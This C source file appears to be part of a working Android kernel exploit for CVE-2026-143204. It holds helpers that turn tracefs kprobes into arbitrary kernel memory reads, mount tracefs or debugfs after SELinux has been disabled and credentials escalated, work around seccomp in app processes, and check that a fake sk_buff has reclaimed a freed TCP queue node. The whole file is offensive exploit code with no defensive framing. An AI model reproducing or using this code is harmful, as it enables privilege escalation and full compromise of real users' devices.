/*
 * CVE-2026-143204 reader helpers: tracefs kprobe arbitrary kernel reads and
 * the pre-purge reclaim verifier.
 *
 * Derived from the public GPL-2.0-only Android port by Yunnijian
 * (AwesomeHyper/CVE-2026-143204).  The tracefs root is probed dynamically
 * so the chain works whether the device mounts tracefs at
 * /sys/kernel/tracing or exposes it through debugfs.
 */
#include <sys/mount.h>

#define TRACE_DEFAULT_ROOT "/sys/kernel/tracing"
#define TRACE_DEBUG_ROOT   "/sys/kernel/debug/tracing"
#define ARM64_SYS_FINIT    273L

static char g_trace_root[160] = TRACE_DEFAULT_ROOT;
static int g_kread_app_mode = -1;
static int g_kread_app_announced;

static int kread_probe_seccomp_mode(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    int mode = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Seccomp:", 8)) {
            mode = atoi(line + 8);
            break;
        }
    }
    fclose(f);
    return mode != 0;
}

static int kread_app_mode_active(void)
{
    if (g_kread_app_mode < 0)
        g_kread_app_mode = kread_probe_seccomp_mode();
    return g_kread_app_mode;
}

static void kread_set_app_mode(int mode)
{
    g_kread_app_mode = mode;
}

static int tf_path(char *out, size_t cap, const char *rel)
{
    int n = snprintf(out, cap, "%s/%s", g_trace_root, rel);

    return n < 0 || (size_t)n >= cap ? -ENAMETOOLONG : 0;
}

static int trace_root_ready(const char *root)
{
    char path[256];
    int fd;

    snprintf(path, sizeof(path), "%s/kprobe_events", root);
    /* access(2) checks the real UID; the exploit currently has euid 2000
     * with CAP_DAC_OVERRIDE only in its effective set.  Probe with open(). */
    fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    close(fd);
    return 1;
}

/*
 * Called after selinux_state.enforcing -> 0 and cred->cap_effective.lo ->
 * 0xffffffff.  The tracefs root is mounted lazily on most Android builds;
 * mount it explicitly if init left it unmounted.
 */
static int ensure_tracefs(void)
{
    static const char *const roots[] = {
        TRACE_DEFAULT_ROOT, TRACE_DEBUG_ROOT
    };
    unsigned int i;

    for (i = 0; i < sizeof(roots) / sizeof(roots[0]); i++) {
        if (trace_root_ready(roots[i])) {
            snprintf(g_trace_root, sizeof(g_trace_root), "%s", roots[i]);
            sb_log("[*] tracefs root=%s\n", g_trace_root);
            return 0;
        }
    }

    if (kread_app_mode_active()) {
        sb_log("VERIFY_FAIL tracefs unavailable in app mode; "
               "seccomp blocks mount(2)\n");
        return -1;
    }

    (void)mkdir("/sys/kernel/tracing", 0755);
    if (mount("tracefs", "/sys/kernel/tracing", "tracefs", 0, NULL) == 0 ||
        errno == EBUSY) {
        if (trace_root_ready(TRACE_DEFAULT_ROOT)) {
            snprintf(g_trace_root, sizeof(g_trace_root), "%s",
                     TRACE_DEFAULT_ROOT);
            sb_log("[*] tracefs mounted at %s\n", g_trace_root);
            return 0;
        }
    }

    (void)mkdir("/sys/kernel/debug", 0755);
    (void)mount("debugfs", "/sys/kernel/debug", "debugfs", 0, NULL);
    if (trace_root_ready(TRACE_DEBUG_ROOT)) {
        snprintf(g_trace_root, sizeof(g_trace_root), "%s", TRACE_DEBUG_ROOT);
        sb_log("[*] tracefs root=%s\n", g_trace_root);
        return 0;
    }

    sb_log("VERIFY_FAIL tracefs unavailable errno=%d\n", errno);
    return -1;
}

static int tf_write(const char *rel, const char *text)
{
    char path[256];
    size_t len = strlen(text);
    ssize_t n;
    int fd;
    int rc = 0;

    if (tf_path(path, sizeof(path), rel) != 0)
        return -ENAMETOOLONG;
    fd = open(path, O_WRONLY);
    if (fd < 0)
        return -errno;
    n = write(fd, text, len);
    if (n != (ssize_t)len)
        rc = -EIO;
    close(fd);
    return rc;
}

static void tf_trunc(const char *rel)
{
    char path[256];
    int fd;

    if (tf_path(path, sizeof(path), rel) != 0)
        return;
    fd = open(path, O_WRONLY | O_TRUNC);
    if (fd >= 0)
        close(fd);
}

static char *tf_read_all(const char *rel, size_t *len_out)
{
    char path[256];
    size_t cap = 1U << 20, len = 0;
    char *buf;
    int fd;

    if (tf_path(path, sizeof(path), rel) != 0)
        return NULL;
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return NULL;
    buf = malloc(cap);
    if (!buf) {
        close(fd);
        return NULL;
    }
    for (;;) {
        ssize_t n;

        if (len + 1 >= cap)
            break;
        n = read(fd, buf + len, cap - len - 1);
        if (n <= 0)
            break;
        len += (size_t)n;
    }
    close(fd);
    buf[len] = 0;
    if (len_out)
        *len_out = len;
    return buf;
}

static uint64_t trace_hex(const char *line, const char *key)
{
    const char *p = strstr(line, key);

    if (!p)
        return 0;
    return strtoull(p + strlen(key), NULL, 16);
}

static char *find_trace_line(char *text, const char *needle)
{
    char *line = text;

    while (line && *line) {
        char *nl = strchr(line, '\n');
        char *end = nl ? nl : line + strlen(line);
        char save = *end;

        *end = 0;
        if (strstr(line, needle) && strstr(line, "w0=")) {
            *end = save;
            return line;
        }
        *end = save;
        if (!nl)
            break;
        line = nl + 1;
    }
    return NULL;
}

/* Arbitrary 64-bit kernel reads via a kprobe with @addr fetch args.
 * Shell/root mode uses capable() + finit_module(-1).  An app process has
 * a zygote seccomp filter that kills finit_module(2), so app mode uses
 * ns_capable() + prlimit64() on a different-uid task instead. */
static int kread_addrs(const uint64_t *addrs, int n, uint64_t *out)
{
    static unsigned int seq;
    char name[32], needle[40], spec[1024], path[256], filt[64];
    int app = kread_app_mode_active();
    int i, len, got = 0, attempt;

    if (n < 1 || n > 8)
        return -1;
    if (app && !g_kread_app_announced) {
        g_kread_app_announced = 1;
        sb_log("[*] kread: app trigger ns_capable + prlimit64\n");
    }
    seq++;
    snprintf(name, sizeof(name), "rd%u", seq);
    snprintf(needle, sizeof(needle), "%s:", name);
    len = snprintf(spec, sizeof(spec), "p:%s %s", name,
                   app ? "ns_capable" : "capable");
    for (i = 0; i < n; i++)
        len += snprintf(spec + len, sizeof(spec) - (size_t)len,
                        " w%d=@0x%llx", i,
                        (unsigned long long)addrs[i]);
    snprintf(spec + len, sizeof(spec) - (size_t)len, "\n");
    snprintf(path, sizeof(path), "-:kprobes/%s\n", name);
    tf_write("kprobe_events", path);
    if (tf_write("kprobe_events", spec) != 0) {
        sb_log("[*] kread: probe write failed\n");
        return -1;
    }
    if (app) {
        snprintf(path, sizeof(path), "events/kprobes/%s/filter", name);
        snprintf(filt, sizeof(filt), "common_pid == %ld\n",
                 (long)syscall(__NR_gettid));
        tf_write(path, filt);
    }
    snprintf(path, sizeof(path), "events/kprobes/%s/enable", name);
    tf_write(path, "1\n");
    tf_trunc("trace");
    tf_write("tracing_on", "1\n");
    for (attempt = 0; attempt < 4 && !got; attempt++) {
        char *buf;

        if (app) {
            struct {
                uint64_t cur;
                uint64_t max;
            } old_rlimit;

            /* pid 1 has uid 0, so an app uid differs and prlimit64
             * reaches ns_capable(CAP_SYS_RESOURCE).  The read result is
             * harmless; we only need the kprobe to fire. */
            (void)syscall(__NR_prlimit64, 1, 7 /* RLIMIT_NOFILE */,
                          NULL, &old_rlimit);
        } else {
            (void)syscall(ARM64_SYS_FINIT, -1L, "", 0L);
        }
        usleep(3000);
        tf_write("tracing_on", "0\n");
        buf = tf_read_all("trace", NULL);
        if (buf) {
            char *line = find_trace_line(buf, needle);

            if (line) {
                char key[16];
                int ok = 1;

                for (i = 0; i < n; i++) {
                    snprintf(key, sizeof(key), "w%d=", i);
                    if (!strstr(line, key)) {
                        ok = 0;
                        break;
                    }
                    out[i] = trace_hex(line, key);
                }
                got = ok;
            }
            free(buf);
        }
        if (!got)
            tf_write("tracing_on", "1\n");
    }
    tf_write("tracing_on", "0\n");
    snprintf(path, sizeof(path), "events/kprobes/%s/enable", name);
    tf_write(path, "0\n");
    snprintf(path, sizeof(path), "-:%s\n", name);
    tf_write("kprobe_events", path);
    return got ? 0 : -1;
}

/* Fetch a socket's `struct sock *` by probing tcp_getsockopt and issuing
 * one TCP_INFO getsockopt on the descriptor. */
static int kprobe_tcp_sk(int fd, uint64_t *sk_out)
{
    char filt[64];
    uint64_t sk = 0;
    int attempt;

    tf_write("kprobe_events", "-:kprobes/gsk\n");
    if (tf_write("kprobe_events",
                 "p:gsk tcp_getsockopt sk=$arg1:x64\n") != 0) {
        sb_log("[*] verify: sk probe write failed\n");
        return -1;
    }
    snprintf(filt, sizeof(filt), "common_pid == %d\n", (int)getpid());
    tf_write("events/kprobes/gsk/filter", filt);
    tf_write("events/kprobes/gsk/enable", "1\n");
    for (attempt = 0; attempt < 3 && !sk; attempt++) {
        struct tcp_info info;
        socklen_t len = sizeof(info);
        char *buf;

        tf_trunc("trace");
        tf_write("tracing_on", "1\n");
        memset(&info, 0, sizeof(info));
        (void)getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len);
        usleep(2000);
        tf_write("tracing_on", "0\n");
        buf = tf_read_all("trace", NULL);
        if (buf) {
            char *line = strstr(buf, "gsk:");

            while (line) {
                char *beg = line;

                while (beg > buf && beg[-1] != '\n')
                    beg--;
                sk = trace_hex(beg, "sk=");
                if (sk)
                    break;
                line = strstr(line + 4, "gsk:");
            }
            free(buf);
        }
    }
    tf_write("events/kprobes/gsk/enable", "0\n");
    tf_write("kprobe_events", "-:gsk\n");
    if (!sk)
        return -1;
    *sk_out = sk;
    return 0;
}

/* Pre-purge reclaim check: read the victim's out_of_order_queue rb_node
 * (tcp_sock + tcp_ooo_queue_off) and confirm the stale node carries our
 * fake sk_buff (single-node tree, parent_color=3, sk, destructor,
 * truesize/users). */
static int stageb_verify_reclaim(struct stage_b *st, uint64_t target,
                                 uint32_t delta)
{
    uint64_t sk = 0, root = 0, v[6], addrs[6];

    if (kprobe_tcp_sk(st->race.victim_fd, &sk) != 0 || !sk) {
        sb_log("[*] SB verify: sk probe failed\n");
        return 0;
    }
    addrs[0] = sk + g_prof.tcp_ooo_queue_off;
    if (kread_addrs(addrs, 1, &root) != 0) {
        sb_log("[*] SB verify: root kread failed\n");
        return 0;
    }
    if (!root) {
        sb_log("[*] SB verify: ooo root null\n");
        return 0;
    }
    addrs[0] = root;
    addrs[1] = root + 0x08U; /* rb_node.rb_right */
    addrs[2] = root + 0x10U; /* rb_node.rb_left */
    addrs[3] = root + g_prof.skb_sk_off;
    addrs[4] = root + g_prof.skb_destructor_off;
    addrs[5] = root + g_prof.skb_truesize_off;
    if (kread_addrs(addrs, 6, v) != 0) {
        sb_log("[*] SB verify: field kread failed\n");
        return 0;
    }
    if (v[0] == 3U && v[1] == 0U && v[2] == 0U &&
        v[3] == target - g_prof.sk_omem_alloc_off &&
        v[4] == g_prof.sym_sock_ofree + st->slide &&
        v[5] == ((UINT64_C(1) << 32) | (uint64_t)delta))
        return 1;
    sb_log("[*] SB verify: node not fake root=%#" PRIx64 " f=%#" PRIx64
           " %#" PRIx64 " %#" PRIx64 " %#" PRIx64 " %#" PRIx64 " %#" PRIx64
           "\n", root, v[0], v[1], v[2], v[3], v[4], v[5]);
    return 0;
}

static uint64_t read_status_cap(const char *key)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    size_t klen = strlen(key);
    uint64_t v = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, key, klen)) {
            (void)sscanf(line + klen, "%llx",
                         (unsigned long long *)&v);
            break;
        }
    }
    fclose(f);
    return v;
}
